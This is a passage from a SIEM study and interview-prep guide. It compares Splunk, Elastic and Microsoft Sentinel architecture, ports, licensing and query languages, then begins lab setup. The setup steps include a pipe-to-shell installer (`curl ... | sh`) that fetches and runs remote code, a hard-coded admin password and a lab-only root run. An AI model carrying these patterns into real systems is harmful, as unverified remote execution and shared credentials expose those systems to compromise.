**Search modes:** **Fast** (no field discovery), **Smart** (default; field discovery only for non-transforming searches), **Verbose** (everything; slowest).

### Scaling and high availability

**Indexer clustering:**

* **Replication Factor (RF):** how many **copies of the raw data** exist across peers (default 3). The cluster survives RF − 1 peer failures.
* **Search Factor (SF):** how many of those copies are **searchable** (have tsidx files) (default 2). SF ≤ RF.
* The **Cluster Manager** keeps the cluster complete. **Peers** replicate buckets to each other. A **multisite** cluster spreads copies across data centres (`site_replication_factor`).
* **Forwarder load balancing:** UFs rotate between indexers (`autoLBFrequency`). **Indexer acknowledgement** (`useACK=true`) guarantees delivery.

**Search head clustering (SHC):**

* At least 3 members. A **captain** is elected (RAFT consensus) and schedules searches and replicates knowledge objects.
* Apps are pushed by the **Deployer**. The KV store is replicated.

### Ports

| Port | Use |
|------|-----|
| 8000 | Splunk Web |
| 8089 | splunkd management/REST API (also DS, CM, license traffic) |
| 9997 | Forwarder → indexer data (convention) |
| 8088 | HTTP Event Collector |
| 514 | Syslog (if Splunk listens directly; not recommended in production) |
| 8191 | KV store |
| 9887 | Indexer cluster replication (convention) |
| 8065 | App server (internal Python) |

### Licensing and editions

* **Splunk Enterprise:** licensed by **daily ingest volume (GB/day)** or by **workload/compute (SVC)**. Exceeding the licence produces a warning. Repeated violations used to block search; current versions do not block search for most licence types.
* **Trial:** 60 days of Enterprise, up to 500 MB/day. After that, the **Free** licence: 500 MB/day, no users/authentication, no alerting, no distributed search.
* **Splunk Cloud Platform:** the SaaS version (Victoria / Classic experience).
* **Premium apps:** **Splunk Enterprise Security (ES)** is the SIEM app (notables/findings, correlation searches, risk-based alerting, incident review, asset and identity framework). **Splunk SOAR** handles automation. **UBA** handles behaviour analytics.
* Splunk has been part of **Cisco** since 2024. Splunk 10.x is the current major release line. The SPL in this guide works on 9.x and 10.x.

### Knowledge objects (often asked)

Field extractions, **field aliases**, **calculated fields** (`EVAL-` in props), **lookups**, **event types** (saved search filters), **tags**, **macros**, **saved searches/reports/alerts**, **data models**, **workflow actions**, dashboards. Each has a **permission scope**: private, app, or global (system).

---

## 2.2 Elastic Stack (ELK) and Elastic Security

### Big picture

```
 DATA SOURCES              COLLECTION / PROCESSING                STORAGE + SEARCH         UI
 ───────────               ──────────────────────                ────────────────         ──
 Hosts      ──► Elastic Agent (managed by Fleet Server :8220) ─┐
 Hosts      ──► Beats (Filebeat, Winlogbeat, Packetbeat) ──────┼──► Ingest pipelines ──► Elasticsearch ◄──► Kibana :5601
 Syslog/API ──► Logstash (input → filter → output) ────────────┘    (on ingest nodes)     cluster :9200     (Discover, Dashboards,
                                                                                            (Lucene)         Security app)
```

"ELK" = **E**lasticsearch + **L**ogstash + **K**ibana. Add Beats and you get the "Elastic Stack". **Elastic Security** = the SIEM and endpoint (Elastic Defend) features inside Kibana.

### Components

| Component | What it does |
|-----------|-------------|
| **Elasticsearch** | Distributed search and analytics engine built on **Apache Lucene**. Stores JSON **documents** in **indices**. REST API on 9200 |
| **Kibana** | Web UI: Discover, Dashboards, Lens, Maps, Dev Tools, Stack Management, **Security app** (alerts, rules, timelines, cases) |
| **Elastic Agent** | One unified agent. Uses **integrations** (System, Windows, Nginx, AWS ...) that come with ready-made parsing pipelines, dashboards and mappings. Can also run **Elastic Defend** (EDR) |
| **Fleet / Fleet Server** | Central management of Elastic Agents (agent policies) from Kibana, similar to the Splunk Deployment Server |
| **Beats** | Older single-purpose shippers: **Filebeat** (files), **Winlogbeat** (Windows event logs), **Packetbeat** (network), **Auditbeat** (auditd/FIM), **Metricbeat** (metrics), **Heartbeat** (uptime) |
| **Logstash** | Heavy ETL pipeline: `input {}` → `filter {}` (grok, mutate, date, geoip, kv) → `output {}`. Has a persistent queue. Similar to a Splunk Heavy Forwarder |
| **Ingest pipelines** | Lightweight processing **inside Elasticsearch** (ingest nodes) using processors such as `grok`, `dissect`, `kv`, `csv`, `date`, `rename`, `set`, `geoip`, `user_agent`, `script` |

### Core data concepts (learn these words)

| Elastic term | Rough database / Splunk analogy | Explanation |
|--------------|---------------------------------|-------------|
| **Document** | Row / event | One JSON object |
| **Field** | Column / field | Key in the JSON |
| **Index** | Table / Splunk index | Collection of documents with a **mapping** |
| **Mapping** | Schema | Field data types: `keyword`, `text`, `ip`, `date`, `long`, `geo_point`, `wildcard` ... |
| **Shard** | Partition | An index is split into **primary shards**. Each shard is a Lucene index |
| **Replica** | Copy | A copy of a primary shard on another node (HA + more search capacity) |
| **Segment** | — | Immutable piece of a shard. Many small segments are merged over time |
| **Data stream** | Splunk index with automatic rollover | Append-only time-series abstraction over hidden **backing indices** (`.ds-logs-nginx.access-default-2026.03.11-000001`) |
| **Index template** | Splunk `indexes.conf` + `props` | Mappings and settings applied to new indices matching a pattern |
| **Data view** (formerly index pattern) | — | Kibana's pointer to one or more indices (`novatech-*`) plus the time field |

### `text` vs `keyword` (asked very often)

| | `text` | `keyword` |
|-|--------|-----------|
| Stored as | **Analysed**: split into lowercase tokens (`"Failed password for root"` → `failed`, `password`, `for`, `root`) | Exact whole value (`"Failed password for root"`) |
| Good for | Full-text search (`message: password`) | Exact match, aggregations, sorting, terms |
| Case-sensitive? | No (after analysis) | **Yes** |
| Aggregations? | No (unless fielddata is enabled; don't do it) | Yes (uses **doc values**, a columnar store) |

Dynamic mapping turns a new string into **`text` with a `.keyword` sub-field**. That is why you often see `user.name.keyword` in Kibana.

**Inverted index:** a map of term → list of documents containing it. This is why searching for a word across billions of documents is fast. **Doc values** are a column-oriented structure used for sorting and aggregations.

### Data path: how a document becomes searchable

```
Agent/Beat/Logstash ──HTTP bulk──► coordinating node ──► ingest pipeline (parse, enrich)
   ──► routed to primary shard (hash of _id % number_of_primary_shards)
   ──► written to in-memory buffer + TRANSLOG (durability)
   ──► REFRESH (default every 1s) creates a new segment → document is now SEARCHABLE  ("near real-time")
   ──► replicated to replica shards
   ──► FLUSH: Lucene commit to disk, translog trimmed
   ──► MERGE: small segments merged in the background
```

### Node roles

| Role | Job |
|------|-----|
| `master` (master-eligible) | Cluster state: indices, mappings, shard allocation. Use **3 master-eligible nodes** to avoid **split-brain** (voting quorum) |
| `data_hot` / `data_content` | Fast SSD, new data, indexing + heavy search |
| `data_warm` | Older, read-mostly data |
| `data_cold` | Rarely searched, can use searchable snapshots |
| `data_frozen` | Fully on object storage (S3/Azure Blob) via searchable snapshots, cheapest |
| `ingest` | Runs ingest pipelines |
| `ml` | Machine-learning jobs (anomaly detection) |
| coordinating-only | Routes requests and merges results (like a Splunk search head) |
| `transform`, `remote_cluster_client` | Transforms; cross-cluster search |

### Storage lifecycle: ILM

**Index Lifecycle Management (ILM)** moves data through phases automatically:

```
HOT (write, rollover at 50 GB or 30 days) → WARM (read-only, shrink/forcemerge) → COLD (searchable snapshot)
→ FROZEN (object storage, partially cached) → DELETE
```

Compare with Splunk: hot/warm/cold/frozen buckets. The names are almost identical, which makes them easy to remember. Newer deployments can use **data stream lifecycle (DSL)**, a simpler retention-only option.

### Search: the query languages

| Language | Where | Example | Use |
|----------|-------|---------|-----|
| **Kibana KQL** | Kibana search bar (Discover, dashboards, rules) | `event.code : "4625" and source.ip : 198.51.100.150` | Quick filtering. No aggregation, **no regex** |
| **Lucene query syntax** | Kibana (switch language), `query_string` | `event.code:4625 AND user.name:/adm.*/` | Filtering with regex, fuzzy and proximity |
| **Query DSL** | REST API (`GET index/_search`) | `{"query":{"bool":{"filter":[...]}}}` | What everything compiles to. Full power |
| **ES\|QL** | Discover, Dev Tools, rules, dashboards | `FROM novatech-windows \| STATS c=COUNT(*) BY source.ip` | Piped analytics, similar to SPL and Kusto. **GA since 8.14** |
| **EQL** | Security app, Dev Tools | `sequence by host.name [process where ...] [network where ...]` | Event sequences and process trees |
| **SQL** | `_sql` API | `SELECT ...` | Familiar for SQL users |

**Query context vs filter context** in the DSL: `must`/`should` **score** relevance. `filter`/`must_not` give a **yes/no** answer, are **cached** and are **faster**. Security searches should use filter context.

### Scaling and HA

* **Shards:** set at index creation (primaries can't change without reindex/split/shrink). **Replicas** can change at any time.
* Sizing rule of thumb: **10–50 GB per shard**. Avoid **oversharding** (thousands of tiny shards waste heap).
* **Cluster health:** 🟢 green (all shards assigned) / 🟡 yellow (all primaries OK, some replicas unassigned; normal on a single node) / 🔴 red (a primary is missing, so data is unavailable).
* **Cross-cluster search (CCS)** and **cross-cluster replication (CCR)** for multi-region setups.
* **Snapshots** to S3/Azure/GCS for backup.

### Ports

| Port | Use |
|------|-----|
| 9200 | Elasticsearch REST API (HTTP) |
| 9300 | Node-to-node transport |
| 5601 | Kibana |
| 5044 | Beats → Logstash (convention) |
| 8220 | Fleet Server |
| 9600 | Logstash monitoring API |

### Licensing and deployment

* **Self-managed:** **Free & Open ("Basic")** includes Elasticsearch, Kibana, Discover, **Elastic Security SIEM with detection rules**, Timelines, Cases and basic Elastic Defend. **Platinum/Enterprise** (paid; 30-day trial available) add **ML anomaly detection**, some advanced rule features and connectors, searchable snapshots (Enterprise), and more.
* **Elastic Cloud Hosted** (managed clusters) and **Elastic Cloud Serverless** (Security projects, no cluster management).
* Licence: Elastic License 2.0 / SSPL, and since 2024 also **AGPL** as an option for the source code.
* Current major line: **9.x** (9.0 released in 2025). Everything here also works on late 8.x versions, except where noted (for example, `LOOKUP JOIN` needs 8.18/9.0+).

### Elastic Security pieces

| Piece | What it is |
|-------|-----------|
| **Detection rules** | Run on a schedule. Types: Custom query (KQL/Lucene), Threshold, **EQL** (sequences), **ES\|QL**, Indicator match (threat intel), New terms, Machine learning. 1,000+ **prebuilt rules** mapped to MITRE |
| **Alerts** | Created by rules, stored in `.alerts-security.alerts-*` |
| **Timeline** | Investigation workspace (add events, notes, pin) |
| **Cases** | Case management (can push to Jira/ServiceNow) |
| **Entity analytics** | Host/user risk scores, asset criticality |
| **Attack Discovery / AI Assistant** | LLM-based alert summarisation (paid tiers) |

---

## 2.3 Microsoft Sentinel

### Big picture

```
 DATA SOURCES                         CONNECTORS                      LOG ANALYTICS WORKSPACE           MICROSOFT SENTINEL
 ─────────────                        ──────────                      ───────────────────────           ──────────────────
 Microsoft 365 / Entra ID / Defender ─► service-to-service connectors ─┐
 Azure resources                     ─► diagnostic settings          ─┤      Tables:                     Analytics rules → Alerts → INCIDENTS
 Windows VMs / on-prem servers       ─► Azure Monitor Agent (AMA) + DCR─┼──►  SecurityEvent, Syslog,   ◄──► Hunting, Workbooks, UEBA,
 Linux / firewalls (Syslog, CEF)     ─► AMA on a Linux log forwarder  ─┤      CommonSecurityLog,          Threat intelligence, Watchlists,
 Any app / SaaS                      ─► Logs Ingestion API / CCP     ─┘      SigninLogs, *_CL ...        Automation rules + Playbooks (Logic Apps)
                                                                         (queried with KQL)                → now inside the Microsoft Defender portal
```

Sentinel is **SaaS and cloud-native**. There are no servers to install, scale or patch. You pay for **data ingested and retained**. Microsoft runs the storage engine (the Azure Data Explorer / Kusto technology behind Log Analytics).

> **Portal change (2024–2026):** Sentinel is now part of the **unified Microsoft Defender portal** (`security.microsoft.com`) together with Defender XDR. Microsoft has announced that the Sentinel experience in the Azure portal will be retired. New customers are onboarded directly to the Defender portal. The concepts and KQL are the same in both portals. Only the menu locations change.

### Components

| Component | What it does | Splunk / Elastic analogy |
|-----------|-------------|--------------------------|
| **Log Analytics workspace** | The data store. Data is organised in **tables** with fixed schemas. Queried with KQL | Indexes / indices |
| **Tables** | `SecurityEvent`, `Syslog`, `CommonSecurityLog`, `SigninLogs`, `AuditLogs`, `DeviceProcessEvents` (Defender), custom `*_CL` | Index + sourcetype |
| **Data connectors** | Bring data in. Installed from the **Content hub** as part of solutions | TAs / Integrations |
| **Azure Monitor Agent (AMA)** | Agent for Windows/Linux. Replaced the legacy Log Analytics agent (MMA/OMS), which was retired in **Aug 2024** | UF / Elastic Agent |
| **Data Collection Rule (DCR)** | Defines **what** to collect (for example, which event IDs, which syslog facilities), optional **KQL transformation** (filter or modify at ingest), and **destination** table | `inputs.conf` + `props/transforms` / ingest pipeline |
| **Data Collection Endpoint (DCE)** | HTTPS endpoint used by some ingestion paths (Logs Ingestion API, custom text logs) | HEC |
| **Analytics rules** | Detection logic (KQL) that creates **alerts**, grouped into **incidents** | Correlation searches / detection rules |
| **Incidents** | Case object with alerts, entities, owner, status, severity, comments, tasks | Notables/findings / Elastic Cases |
| **Entities** | Account, Host, IP, URL, File, Process ... mapped from query columns | ES asset & identity / ECS fields |
| **Workbooks** | Interactive dashboards (Azure Monitor Workbooks) | Dashboards |
| **Hunting** | Saved hunting queries, **bookmarks**, livestream, hunts | Saved searches / Timelines |
| **Notebooks** | Jupyter notebooks (MSTICPy) | — |
| **Watchlists** | CSV lists (VIP users, allowed IPs, assets) queried with `_GetWatchlist()` | Lookups / enrich |
| **Threat intelligence** | IOCs from TAXII feeds, Defender TI, upload. Tables `ThreatIntelIndicators` / `ThreatIntelObjects` (the older one is `ThreatIntelligenceIndicator`) | Threat intel lookups / indicator index |
| **UEBA** | Behaviour baselines; tables `BehaviorAnalytics`, `IdentityInfo`, `UserPeerAnalytics` | Splunk UBA / Elastic ML |
| **Automation rules** | Simple, centrally managed actions on incidents (assign, tag, change severity, close, run playbook) | — |
| **Playbooks** | **Azure Logic Apps** workflows (SOAR): block IP, disable user, post to Teams | Splunk SOAR |
| **Content hub** | Marketplace of **solutions** (connectors + rules + workbooks + parsers + playbooks) | Splunkbase / Elastic integrations |
| **ASIM** | Normalisation parsers: `_Im_Authentication`, `_Im_NetworkSession`, `_Im_ProcessEvent` ... | CIM data models / ECS |
| **Repositories** | Deploy content from GitHub/Azure DevOps (detection-as-code) | — |

### Data path

```
Source ──► Connector/agent ──► (DCR transformation: KQL filter/parse at ingest) ──► table in workspace
       ──► Analytics rule runs on schedule (e.g. every 5 min, looking back 1 h)
       ──► results above threshold ──► ALERT (SecurityAlert table) ──► INCIDENT (SecurityIncident table)
       ──► Automation rule ──► Playbook (Logic App) ──► analyst investigates in the incident page
```

### Storage: table plans and retention

| Plan / tier | Use | Query ability | Cost |
|-------------|-----|---------------|------|
| **Analytics** | Security-relevant, frequently queried data | Full KQL, alerts, all features | Highest |
| **Basic** | High-volume, low-value logs (verbose firewall, debug) | Limited KQL, 30-day interactive, pay per query | Lower |
| **Auxiliary** | Very high-volume, rarely needed logs | Limited KQL, slow, pay per query | Lowest |
| **Sentinel data lake** (2025) | Long-term, cheap storage for large-scale hunting and AI/analytics jobs | Lake queries/jobs, KQL & notebooks | Low |

* **Interactive retention:** Analytics tables get **90 days free with Sentinel** and can be extended up to **2 years**.
* **Long-term retention (archive):** up to **12 years** total. Restore or **search jobs** to bring it back.
* **Free data:** Azure Activity, Office 365 audit (Exchange/SharePoint/Teams), and Defender alerts/incidents are ingested free.
* **Pricing:** pay-as-you-go **per GB**, or **commitment tiers** (100 GB/day, 200 GB/day ...) for a discount.

### Scaling and HA

Fully managed by Microsoft. You choose the **workspace region** (for example, *Central India* for data residency). Large companies use **multiple workspaces** (per region or per subsidiary) and query across them with `workspace("name").Table` / `union`. MSSPs use **Azure Lighthouse** to manage customer workspaces from one tenant. That is a very common setup in Indian MSSPs.

### Roles (RBAC)

**Microsoft Sentinel Reader** (view), **Responder** (manage incidents), **Contributor** (create rules and workbooks), **Automation Contributor** (attach playbooks to automation rules), **Playbook Operator** (run playbooks). In the Defender portal, **Unified RBAC** can also be used.

### Analytics rule types

| Type | Idea |
|------|------|
| **Scheduled** | Your KQL runs every N minutes/hours over a lookback window (up to 14 days). Most common |
| **NRT (near-real-time)** | Runs every minute. Simpler queries. Limited number per workspace |
| **Microsoft Security** | Creates incidents from Defender/Entra alerts (less needed in the unified portal, where Defender XDR correlation does this) |
| **Fusion / multistage attack detection** | ML correlates low-fidelity signals into high-fidelity multi-stage incidents |
| **ML Behavior Analytics** | Built-in anomaly models (for example, anomalous SSH or RDP logins) |
| **Threat Intelligence** | Matches TI indicators against your logs |
| **Anomaly** | Configurable ML anomaly templates |

---

## 2.4 Side-by-side: the same concept under different names

Learn this table well. It is the key to switching between SIEMs.

| Concept | Splunk | Elastic | Sentinel |
|---------|--------|---------|----------|
| Where data lives | **Index** (`index=windows`) | **Index / data stream** (`novatech-windows`, `logs-*`) | **Workspace → table** (`SecurityEvent`) |
| Data format label | **sourcetype** | `event.dataset` / `data_stream.dataset` | Table name / `Type` column |
| One record | Event | Document | Row / record |
| Timestamp field | `_time` | `@timestamp` | `TimeGenerated` |
| Original text | `_raw` | `message` / `event.original` | `RawData`, `SyslogMessage` |
| Host field | `host` | `host.name` | `Computer` |
| Collection agent | Universal Forwarder | Elastic Agent / Beats | Azure Monitor Agent (AMA) |
| Agent management | Deployment Server | Fleet | DCRs + Azure Arc / Azure Policy |
| Heavy pre-processing | Heavy Forwarder | Logstash | Logstash plugin / DCR transformation |
| HTTP ingestion | HEC (8088) | `_bulk` API | Logs Ingestion API (via DCE) |
| Parsing config | `props.conf` / `transforms.conf` | Mapping + ingest pipeline | DCR transformation / KQL parsers (functions) |
| Schema | CIM | ECS | ASIM |
| Main query language | **SPL** | **ES\|QL**, Kibana KQL, Lucene, EQL | **KQL (Kusto)** |
| Search UI | Search & Reporting app | Discover | Logs / Advanced hunting |
| Saved filter / snippet | Macro, event type | Saved query | Function (saved KQL) |
| Lookup table | Lookup (CSV / KV store) | Enrich policy / lookup index | Watchlist / `datatable` / `externaldata` |
| Detections | Alerts, ES correlation searches (detections) | Detection rules | Analytics rules |
| Alert object | Triggered alert / ES finding (notable) | Alert | Alert → **Incident** |
| Dashboard | Dashboard Studio / Classic (Simple XML) | Kibana dashboard / Lens | Workbook |
| SOAR | Splunk SOAR | Connectors / Tines / Shuffle (external) | Playbooks (Logic Apps) + automation rules |
| UEBA | Splunk UBA / ES risk | ML jobs, entity risk scoring | UEBA |
| Storage tiers | hot → warm → cold → frozen → thawed | hot → warm → cold → frozen → delete (ILM) | Analytics → Basic/Auxiliary → long-term retention / data lake |
| HA unit | Indexer cluster (RF/SF) | Shards + replicas | Managed by Microsoft |
| Licence model | GB/day or workload | Resource-based (self-managed nodes) / cloud consumption | Pay per GB ingested + retention |
| Deployment | On-prem or Splunk Cloud | On-prem, Elastic Cloud, Serverless | SaaS only (Azure) |

### Strengths and weaknesses (if asked "compare them")

| | Strengths | Weaknesses |
|-|-----------|-----------|
| **Splunk** | Most powerful and mature query language (SPL), huge app ecosystem, flexible schema-on-read, market leader in large enterprises | Expensive per GB, needs infrastructure skills on-prem |
| **Elastic** | Free core, very fast search, open source roots, built-in EDR (Elastic Defend), flexible deployment | Mapping/shard management is hard at scale, several query languages to learn |
| **Sentinel** | No infrastructure, native integration with Microsoft 365/Entra/Defender (free ingest for some data), Logic Apps SOAR, scales automatically | Azure-only, cost grows quickly with volume, less control over storage, depends on the Microsoft ecosystem |

---

## 2.5 Quick self-check

1. Draw Splunk's distributed architecture. Where does parsing happen? What does the UF do?
2. Explain hot/warm/cold/frozen/thawed buckets, and the Elastic ILM equivalent.
3. What are the RF and SF in Splunk? With RF=3 and SF=2, how many indexers can fail without data loss?
4. What is a shard? What is a replica? Why can't you change the primary shard count easily?
5. `text` vs `keyword`: which one can you aggregate on, and why?
6. What happens to a document between `_bulk` and being searchable? (refresh, translog)
7. In Sentinel, what is a DCR and what can a transformation do?
8. What is the difference between an alert and an incident in Sentinel?
9. Name three Sentinel table plans and when you would use each.
10. Fill in the blank: `_time` ↔ `@timestamp` ↔ `________`; `sourcetype` ↔ `________` ↔ table name.


<div style="page-break-before: always"></div>

# Chapter 3 — Lab Setup from Scratch

Goal: by the end of this chapter you have **all three SIEMs running** and know what each install step does, because "How would you deploy X?" is a real interview question.

| SIEM | Lab option used here | Cost | Also good to know (production) |
|------|----------------------|------|-------------------------------|
| Splunk | Splunk Enterprise in **Docker** (or the `.tgz`/`.deb` install) | Free (60-day trial, then the Free licence) | Distributed install: UF → indexers → SH |
| Elastic | **start-local** script (Docker: Elasticsearch + Kibana) | Free (30-day trial features, then Basic) | Elastic Cloud, Fleet + Elastic Agent |
| Sentinel (KQL) | **Azure Data Explorer free cluster** for all KQL practice, plus an **Azure free account with Sentinel** for the portal features | ADX free cluster: free, no card. Azure: free credit + Sentinel trial | AMA + DCR, Content hub connectors |

### What your machine needs

* 16 GB RAM is comfortable (8 GB works if you run one SIEM at a time).
* **Docker Desktop** (Windows/macOS) or Docker Engine (Linux). On Windows use the **WSL 2** backend. Give Docker **6–8 GB of RAM** (Settings → Resources).
* ~20 GB free disk.
* Get the guide and data:

```bash
git clone https://github.com/pentoshi007/prep.git
cd prep/CYBER/SIEM
ls data/raw          # the raw log files you will load
```

---

## 3.1 Splunk Enterprise

### How Splunk is installed (theory)

* **Linux package:** `.tgz` (extract to `/opt/splunk`), `.deb` or `.rpm`. Run as a **non-root** user called `splunk`.
* **Windows:** `.msi` installer.
* First start: accept the licence, create the admin user, then `splunk enable boot-start` to start on boot (systemd).
* `$SPLUNK_HOME` = `/opt/splunk` (Linux) or `C:\Program Files\Splunk`. Configuration lives in `$SPLUNK_HOME/etc/`.

**Config file precedence (frequently asked):** Splunk merges `.conf` files from many folders. Highest priority first, in the global context:

```
1. etc/system/local          ← highest (your manual system-wide changes)
2. etc/apps/<app>/local      (apps in ASCII order: A beats B)
3. etc/apps/<app>/default
4. etc/system/default        ← lowest (never edit this)
```

Rule: **never edit `default/`. Always put changes in `local/`**. Upgrades overwrite `default/`. Use `splunk btool props list --debug` to see which file wins.

### Option A: Docker (fastest)

From `prep/CYBER/SIEM`:

```bash
docker run -d --name splunk \
  -p 8000:8000 -p 8089:8089 -p 8088:8088 -p 9997:9997 \
  -e SPLUNK_START_ARGS=--accept-license \
  -e SPLUNK_GENERAL_TERMS=--accept-sgt-current-at-splunk-com \
  -e SPLUNK_PASSWORD='Novatech@2026' \
  -v "$PWD/data/raw:/opt/novatech/raw:ro" \
  -v "$PWD/data/splunk_app/novatech_lab:/opt/splunk/etc/apps/novatech_lab" \
  splunk/splunk:latest

docker logs -f splunk        # wait for "Ansible playbook complete" (2-4 minutes)
```

| Flag | Meaning |
|------|---------|
| `-p 8000` | Splunk Web. `8089` = management/REST, `8088` = HEC, `9997` = receiving from forwarders |
| `SPLUNK_START_ARGS=--accept-license` | Accepts the licence on first start |
| `SPLUNK_GENERAL_TERMS` | Newer images also require you to accept the Splunk General Terms |
| `SPLUNK_PASSWORD` | Admin password (min. 8 characters) |
| `-v .../raw:/opt/novatech/raw:ro` | Mounts our log files (read-only) into the container |
| `-v .../novatech_lab:...apps/novatech_lab` | Mounts our lab **app** (indexes, inputs, parsing, lookups) |

Open **http://localhost:8000** and log in as `admin` / `Novatech@2026`.

> **Apple Silicon (M1–M4) note:** the official image is x86-64 only. Add `--platform linux/amd64` (slow but works), or use Option B inside an x86 Linux VM.

### Option B: plain Linux (Ubuntu) install

```bash
# 1. download the .deb from splunk.com (free account needed) then:
sudo dpkg -i splunk-*-linux-amd64.deb          # installs to /opt/splunk
sudo /opt/splunk/bin/splunk start --accept-license --run-as-root   # lab only; use a 'splunk' user in prod
# set admin user + password when prompted
sudo /opt/splunk/bin/splunk enable boot-start -systemd-managed 1
# install the lab app + data
sudo cp -r data/splunk_app/novatech_lab /opt/splunk/etc/apps/
sudo mkdir -p /opt/novatech && sudo cp -r data/raw /opt/novatech/raw
sudo /opt/splunk/bin/splunk restart
```

### What the lab app just did

`data/splunk_app/novatech_lab/` is a normal Splunk **app**. This is how real teams ship configuration (often through the Deployment Server).

```
novatech_lab/
├── default/
│   ├── app.conf          app name/version
│   ├── indexes.conf      creates indexes: windows, linux, web, network, cloud (180-day retention)
│   ├── inputs.conf       [monitor://...] stanzas → which file goes to which index/sourcetype
│   ├── props.conf        parsing rules per sourcetype (line breaking, timestamps, KV_MODE, EXTRACT ...)
│   └── transforms.conf   host override regexes + lookup definitions
├── lookups/              threat_intel.csv, assets.csv, users.csv
└── metadata/default.meta permissions (shared globally)
```

Chapter 5 explains every line. For now, verify the data arrived:

```spl
| tstats count where (index=windows OR index=linux OR index=web OR index=network OR index=cloud) by index, sourcetype
```

Expected result (all time):

| index | sourcetype | count |
|-------|-----------|------:|
| cloud | novatech:signin | 65 |
| linux | linux_secure | 525 |
| network | novatech:dns | 1175 |
| network | novatech:fw | 1847 |
| web | access_combined | 3470 |
| windows | novatech:sysmon | 288 |
| windows | novatech:winsec | 384 |

> `tstats` reads only index-time metadata, so it is the fastest way to count. You will meet it again in Chapter 15. If a count is 0, check `index=_internal source=*splunkd.log* (ERROR OR WARN) TailReader OR DateParserVerbose`.

### Production install (theory you should be able to explain)

1. Install **indexers** (or an indexer cluster plus a **Cluster Manager**) and enable receiving on **9997**: `splunk enable listen 9997`.
2. Install a **search head** and add the indexers as **search peers** (or connect the SH to the cluster manager).
3. Install a **Deployment Server** and create **server classes** (for example, "all Windows DCs").
4. Install the **Universal Forwarder** on endpoints:
   ```bash
   splunk add forward-server idx1.corp.local:9997      # → outputs.conf
   splunk set deploy-poll ds.corp.local:8089          # → deploymentclient.conf
   ```
5. Push **TAs** (Technology Add-ons such as *Splunk Add-on for Microsoft Windows*, *Unix and Linux*, *Palo Alto*) from the DS. TAs hold the inputs and parsing for each technology.
6. On the SH install **Splunk Enterprise Security** (optional premium SIEM app).

**Key forwarder files:** `inputs.conf` (what to read), `outputs.conf` (where to send), `deploymentclient.conf` (who manages me), `props.conf` (only for structured data on the UF).

---

## 3.2 Elastic Stack (Elasticsearch + Kibana)

### How Elastic is installed (theory)

* Packages: `.tar.gz`, `.deb`/`.rpm`, Docker images, Kubernetes (**ECK**, Elastic Cloud on Kubernetes), or **Elastic Cloud**.
* Since 8.0, **security is on by default**. The first start auto-generates TLS certificates and the `elastic` superuser password, and prints an **enrollment token** that Kibana uses to connect.
* Main config files: `elasticsearch.yml` (cluster.name, node.name, node.roles, network.host, discovery.seed_hosts), `jvm.options` (heap: set Xms = Xmx, ≤ 50% of RAM, ≤ ~31 GB), `kibana.yml`.
* Linux prerequisite: `vm.max_map_count=262144` (Lucene uses many memory-mapped files).

### Option A: start-local (official one-liner for a local lab)

```bash
curl -fsSL https://elastic.co/start-local | sh
```

This creates the folder `elastic-start-local/` with a Docker Compose setup:

* Elasticsearch → **http://localhost:9200**
* Kibana → **http://localhost:5601**
* User `elastic`. The password and an API key are written to `elastic-start-local/.env` (`ES_LOCAL_PASSWORD`, `ES_LOCAL_API_KEY`)
* A 30-day **trial licence** (so ML and all detection rule types work), then it falls back to Basic

```bash
cd elastic-start-local
./stop.sh    # stop
./start.sh   # start again
./uninstall.sh
```

> **Linux host?** If Elasticsearch keeps restarting, run `sudo sysctl -w vm.max_map_count=262144`.

### Option B: Elastic Cloud trial

Sign up at cloud.elastic.co (14-day trial). Create a **Security** serverless project or a hosted deployment. You get the Elasticsearch endpoint, Kibana URL and `elastic` password. Everything in this guide works there too.

### Load the NovaTech data

```bash
cd prep/CYBER/SIEM
source /path/to/elastic-start-local/.env
ES_URL=http://localhost:9200 ES_USER=elastic ES_PASS="$ES_LOCAL_PASSWORD" ./data/loaders/load_elastic.sh
```

The script runs four plain REST calls, and you should understand each one:

```bash
# 1. index template: mappings for every index named novatech-*
PUT _index_template/novatech            (body = data/elastic/index_template.json)

# 2. two "lookup mode" indices used by ES|QL LOOKUP JOIN
PUT novatech-threatintel   {"settings":{"index.mode":"lookup"}}
PUT novatech-assets        {"settings":{"index.mode":"lookup"}}

# 3. bulk-index all documents (one action line + one document line per event)
POST _bulk?refresh=true                 (body = data/elastic/novatech_bulk.ndjson)

# 4. check
GET _cat/indices/novatech-*?v&h=index,docs.count
```

Expected output of step 4:

```
index                docs.count
novatech-assets               9
novatech-dns               1175
novatech-firewall          1847
novatech-linux              525
novatech-signin              65
novatech-sysmon             288
novatech-threatintel         10
novatech-web               3470
novatech-windows            384
```

### Create data views in Kibana

**Stack Management → Data Views → Create data view**

| Name | Index pattern | Timestamp field |
|------|---------------|-----------------|
| NovaTech – all | `novatech-*` | `@timestamp` |
| NovaTech – windows | `novatech-windows` | `@timestamp` |

(Create one per index if you like. In Discover you switch data views from the top-left menu.)

Go to **Discover**, pick *NovaTech – all*, set the time range to **Mar 10, 2026 00:00 → Mar 12, 2026 00:00** (absolute). You should see 7,754 hits.

> **Elastic Security app:** open **Security → Alerts** once. Kibana creates the alert indices and asks you to install the **prebuilt detection rules** (Rules → Add Elastic rules). Do this in Chapter 13.

### Production install (theory)

1. Install 3 master-eligible nodes (often combined with data roles in small clusters), set `cluster.name`, `node.roles`, `discovery.seed_hosts`, `cluster.initial_master_nodes` (first bootstrap only).
2. Add nodes with `bin/elasticsearch-create-enrollment-token -s node`.
3. Install Kibana, enrol it with a token (`bin/elasticsearch-create-enrollment-token -s kibana`).
4. In Kibana: **Fleet → Add Fleet Server** (port 8220), then create **agent policies** (for example, "Windows endpoints" with the *Windows*, *System* and *Elastic Defend* integrations).
5. Install **Elastic Agent** on endpoints: `elastic-agent install --url=https://fleet:8220 --enrollment-token=<token>`.
6. Set ILM policies and snapshot repositories.

---

## 3.3 Microsoft Sentinel and KQL

Sentinel is SaaS, so there is nothing to install. You need an **Azure subscription**. We use two things:

1. **Azure Data Explorer (ADX) free cluster.** Free, no credit card. It runs the **same KQL engine**, so every Sentinel query in this guide runs there unchanged. This is your main KQL practice lab.
2. **Microsoft Sentinel** on an Azure free account, for the portal-only features (analytics rules, incidents, workbooks, watchlists, automation).

### Part A: KQL lab on Azure Data Explorer (do this first)

1. Open **https://dataexplorer.azure.com/freecluster** and sign in with a Microsoft account (Outlook/Hotmail or work account).
2. **Create cluster** → give a name (for example, `novatech-lab`) and a database name **`NovaTech`**.
